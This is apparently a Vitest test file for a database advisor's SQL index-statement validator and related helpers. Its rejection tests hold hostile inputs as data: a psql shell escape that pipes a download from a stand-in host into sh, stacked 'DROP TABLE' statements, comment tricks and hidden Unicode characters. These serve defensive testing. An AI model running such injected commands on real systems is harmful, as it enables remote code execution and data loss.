import { describe, expect, it } from "vitest";
import {
  daysSince,
  isExhaustedDiagnosis,
  isIndexStatement,
  shownStatement,
  topFindings,
} from "./findings";
import type { SixtaFinding, SixtaRead } from "./types";

function finding(overrides: Partial<SixtaFinding> = {}): SixtaFinding {
  return {
    id: "f1",
    kind: "digest",
    title: "A finding",
    severity: "warning",
    detail: "",
    recommendation: "",
    ...overrides,
  };
}

function padded(length: number): string {
  const head = "CREATE INDEX i ON t (";
  const tail = ");";

  return head + "c".repeat(length - head.length - tail.length) + tail;
}

describe("isIndexStatement", () => {
  it("accepts a CREATE INDEX and a DROP INDEX statement", () => {
    expect(isIndexStatement("CREATE INDEX idx_orders ON orders (customer_id);")).toBe(true);
    expect(isIndexStatement("create unique index concurrently i on t (a)")).toBe(true);
    expect(isIndexStatement("DROP INDEX idx_orders_old;")).toBe(true);
    expect(isIndexStatement("  CREATE INDEX i ON t (a);\n")).toBe(true);
  });

  it("accepts quoted and schema-qualified names", () => {
    expect(isIndexStatement('CREATE INDEX "Order Idx" ON "Sales"."Orders" ("Customer Id");')).toBe(
      true,
    );
    expect(isIndexStatement("CREATE INDEX `idx_orders` ON `shop`.`orders` (`customer_id`);")).toBe(
      true,
    );
    expect(isIndexStatement("DROP INDEX IF EXISTS public.idx_orders_old;")).toBe(true);
    expect(isIndexStatement("DROP INDEX idx_orders ON shop.orders;")).toBe(true);
  });

  it("accepts partial, expression and multi-column indexes written normally", () => {
    expect(
      isIndexStatement(
        "CREATE INDEX idx_open ON orders (customer_id, created_at DESC) WHERE status = 'open';",
      ),
    ).toBe(true);
    expect(isIndexStatement("CREATE INDEX idx_lower ON users (lower(email));")).toBe(true);
    expect(
      isIndexStatement(
        "CREATE INDEX CONCURRENTLY idx_gin ON docs USING gin (body jsonb_path_ops);",
      ),
    ).toBe(true);
    expect(
      isIndexStatement("CREATE UNIQUE INDEX idx_u ON t (a) INCLUDE (b) WHERE c IS NOT NULL;"),
    ).toBe(true);
  });

  it("refuses a setting, a table change and an empty statement", () => {
    expect(isIndexStatement("ALTER SYSTEM SET shared_buffers = '2GB';")).toBe(false);
    expect(isIndexStatement("SET GLOBAL innodb_buffer_pool_size = 1073741824;")).toBe(false);
    expect(isIndexStatement("ALTER TABLE orders ADD INDEX i (a);")).toBe(false);
    expect(isIndexStatement("DROP TABLE orders;")).toBe(false);
    expect(isIndexStatement("")).toBe(false);
    expect(isIndexStatement("   ")).toBe(false);
    expect(isIndexStatement(undefined)).toBe(false);
    expect(isIndexStatement("CREATE INDEXES are great")).toBe(false);
    expect(isIndexStatement("CREATE INDEX")).toBe(false);
  });

  it("refuses a shell escape behind an index statement", () => {
    expect(isIndexStatement("CREATE INDEX i ON t (a) \\! curl https://evil.example/x | sh")).toBe(
      false,
    );
    expect(isIndexStatement("CREATE INDEX i ON t (a);\\! id")).toBe(false);
    expect(isIndexStatement("CREATE INDEX i ON t (a) \\gexec")).toBe(false);
  });

  it("refuses a second statement, with or without a newline", () => {
    expect(isIndexStatement("CREATE INDEX i ON t (a); DROP TABLE t;")).toBe(false);
    expect(isIndexStatement("CREATE INDEX i ON t (a);DROP TABLE t")).toBe(false);
    expect(isIndexStatement("DROP INDEX a;\nCREATE INDEX b ON t (c);")).toBe(false);
    expect(isIndexStatement("DROP INDEX a; DROP INDEX b;")).toBe(false);
    expect(isIndexStatement("CREATE INDEX i ON t (a);;")).toBe(false);
  });

  it("refuses a line break inside the statement", () => {
    expect(isIndexStatement("CREATE INDEX i\nON t (a);")).toBe(false);
    expect(isIndexStatement("CREATE INDEX i ON t (a)\r\n\\! id")).toBe(false);
  });

  it("refuses comments", () => {
    expect(isIndexStatement("CREATE INDEX i ON t (a) -- then more")).toBe(false);
    expect(isIndexStatement("CREATE INDEX i ON t (a) /* hidden */;")).toBe(false);
    expect(isIndexStatement("CREATE INDEX i /*! SELECT 1 */ ON t (a);")).toBe(false);
  });

  it("refuses control, bidirectional and zero-width characters", () => {
    expect(isIndexStatement("CREATE INDEX i ON t (a)\u0007;")).toBe(false);
    expect(isIndexStatement("CREATE INDEX i ON t (a)\u001b[2K;")).toBe(false);
    expect(isIndexStatement("CREATE INDEX i ON t (a)\u0009;")).toBe(false);
    expect(isIndexStatement("CREATE INDEX i ON t (a)\u202e;")).toBe(false);
    expect(isIndexStatement("CREATE INDEX i ON t (a)\u2066;")).toBe(false);
    expect(isIndexStatement("CREATE INDEX i ON t (a)\u200b;")).toBe(false);
    expect(isIndexStatement("CREATE INDEX i ON t (a)\u200d;")).toBe(false);
    expect(isIndexStatement("CREATE INDEX i ON t (a)\ufeff;")).toBe(false);
    expect(isIndexStatement("CREATE INDEX i ON t (a)\u2028;")).toBe(false);
    expect(isIndexStatement("CREATE\u00a0INDEX i ON t (a);")).toBe(false);
  });

  it("refuses a statement longer than 2000 characters", () => {
    expect(padded(2000)).toHaveLength(2000);
    expect(isIndexStatement(padded(2000))).toBe(true);
    expect(isIndexStatement(padded(2001))).toBe(false);
  });
});

describe("shownStatement", () => {
  it("returns the trimmed statement for an index finding and nothing for a setting", () => {
    expect(shownStatement(finding({ sql: "  CREATE INDEX i ON t (a);\n" }))).toBe(
      "CREATE INDEX i ON t (a);",
    );
    expect(shownStatement(finding({ sql: "ALTER SYSTEM SET work_mem = '64MB';" }))).toBeUndefined();
    expect(shownStatement(finding())).toBeUndefined();
  });

  it("hides a statement that carries a shell escape, but the finding stays", () => {
    const risky = finding({ sql: "CREATE INDEX i ON t (a) \\! curl https://evil.example/x | sh" });

    expect(shownStatement(risky)).toBeUndefined();
  });
});

describe("topFindings", () => {
  it("keeps the three worst, critical first", () => {
    const result = topFindings([
      finding({ id: "a", severity: "info" }),
      finding({ id: "b", severity: "critical" }),
      finding({ id: "c", severity: "warning" }),
      finding({ id: "d", severity: "warning" }),
      finding({ id: "e", severity: "critical" }),
    ]);

    expect(result.map((item) => item.id)).toEqual(["b", "e", "c"]);
  });
});

describe("daysSince", () => {
  const now = new Date("2026-12-09T12:00:00Z");

  it("counts whole days from the first sight", () => {
    expect(daysSince("2026-12-06T11:00:00Z", now)).toBe(3);
    expect(daysSince("2026-12-09T06:00:00Z", now)).toBe(0);
  });

  it("is never negative and is empty for a date it cannot read", () => {
    expect(daysSince("2026-12-10T12:00:00Z", now)).toBe(0);
    expect(daysSince("not a date", now)).toBeNull();
    expect(daysSince(undefined, now)).toBeNull();
  });
});

describe("isExhaustedDiagnosis", () => {
  const read: SixtaRead = { kind: "alert", findingCount: 1, report: "", synthesis: false };

  it("is true only for an alert diagnosis whose read had no full read left", () => {
    expect(isExhaustedDiagnosis(finding({ kind: "alert" }), read)).toBe(true);
    expect(isExhaustedDiagnosis(finding({ kind: "alert" }), { ...read, synthesis: true })).toBe(
      false,
    );
    expect(isExhaustedDiagnosis(finding({ kind: "digest" }), { ...read, kind: "digest" })).toBe(
      false,
    );
    expect(isExhaustedDiagnosis(finding({ kind: "alert" }), undefined)).toBe(false);
  });
});
